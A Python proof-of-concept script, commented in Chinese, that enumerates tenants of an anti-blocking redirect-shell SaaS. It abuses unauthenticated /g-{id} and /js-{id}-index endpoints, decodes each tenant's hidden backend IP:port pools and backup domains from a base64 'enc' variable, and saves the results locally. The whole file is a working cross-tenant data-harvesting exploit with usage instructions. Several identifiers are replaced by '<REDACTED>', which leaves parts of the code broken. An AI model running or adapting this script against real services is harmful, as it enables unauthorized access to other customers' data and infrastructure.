#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
防红/防封跳转壳 SaaS 跨租户枚举 PoC
原理：/g-{id} 与 /js-{id}-index 只按整数 id 查表，不校验 Host<->租户绑定、无任何鉴权。
      /g-{id} 中 var enc="<base64>" -> base64 解码 -> '|' 分隔的后端 IP:端口池 + 备用域名。
用法：
    python fanghong_tenant_enum.py https://<HOST> [start_id] [end_id] [--delay 3]
依赖：requests（pip install requests）
"""
import base64
import re
import sys
import time
import os

import requests

UA = <REDACTED>("ARTEX_UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36")


def get(sess, base, path, delay):
    url = base.rstrip("/") + path
    try:
        r = sess.get(url, timeout=20, allow_redirects=False)
    except Exception as e:
        print(f"[!] {path} -> {e}")
        return None
    time.sleep(delay)
    return r


def decode_enc(html):
    """从 /g-{id} 页面里抽 var enc="..." 并 base64 解码"""
    m = <REDACTED>(r'var\s+enc\s*=\s*"([^"]+)"', html)
    if not m:
        return None, None
    raw = m.group(1)
    try:
        plain = base64.b64decode(raw).decode("utf-8", "replace")
    except Exception:
        return raw, None
    parts = [p.strip() for p in plain.split("|") if p.strip()]
    return raw, parts


def meta(html, name):
    m = <REDACTED>(r'var\s+%s\s*=\s*"([^"]*)"' % name, html)
    return m.group(1) if m else ""


def main():
    if len(<REDACTED>) < 2:
        print(__doc__)
        <REDACTED>(1)
    base = <REDACTED>[1]
    start = int(<REDACTED>[2]) if len(<REDACTED>) > 2 else 1
    end = int(<REDACTED>[3]) if len(<REDACTED>) > 3 else 30
    delay = 3.0
    if "--delay" in <REDACTED>:
        delay = float(<REDACTED>[<REDACTED>.index("--delay") + 1])

    sess = requests.Session()
    ses<REDACTED>.update({"User-Agent": UA, "Cache-Control": "no-cache"})

    # --- 0) 阴性基线：id=0 期望 404 "Site not found" ---
    r = get(sess, base, "/g-0", delay)
    if r is not None:
        print(f"[baseline] /g-0 -> {r.status_code} {len(r.content)}B {r.text[:40]!r}")

    os.makedirs("out", exist_ok=True)
    hits = []
    for i in range(start, end + 1):
        r = get(sess, base, f"/g-{i}", delay)
        if r is None:
            <REDACTED>
        if r.status_code == 200 and "enc" in r.text:
            html = r.text
            open(f"out/g-{i}.html", "w", encoding="utf-8", errors="replace").write(html)
            raw, parts = decode_enc(html)
            ename = meta(html, "siteEname")
            port = meta(html, "port")
            print(f"[+] /g-{i} 200 {len(r.content)}B siteEname={ename} port={port} n={len(parts or [])}")
            if parts:
                open(f"out/g-{i}.enc.txt", "w", encoding="utf-8").write("\n".join(parts))
                for p in parts[:5]:
                    print(f"      {p}")
                if len(parts) > 5:
                    print(f"      ... total {len(parts)}")
            hits.append(i)
        elif r.status_code == 404:
            print(f"[-] /g-{i} 404 (site not found)")
        else:
            print(f"[?] /g-{i} {r.status_code} {len(r.content)}B")
        # 顺带取落地页内容接口
        rj = get(sess, base, f"/js-{i}-index?v=1", delay)
        if rj is not None and rj.status_code == 200 and len(rj.content) > 100:
            open(f"out/js-{i}.txt", "wb").write(rj.content)
            print(f"    [js] /js-{i}-index 200 {len(rj.content)}B")
        elif rj is not None and rj.status_code in (301, 302):
            print(f"    [js] /js-{i}-index {rj.status_code} -> {rj.headers.get('Location')}")

    print(f"\n=== done. tenant sites hit: {len(hits)} -> {hits}")


if __name__ == "__main__":
    main()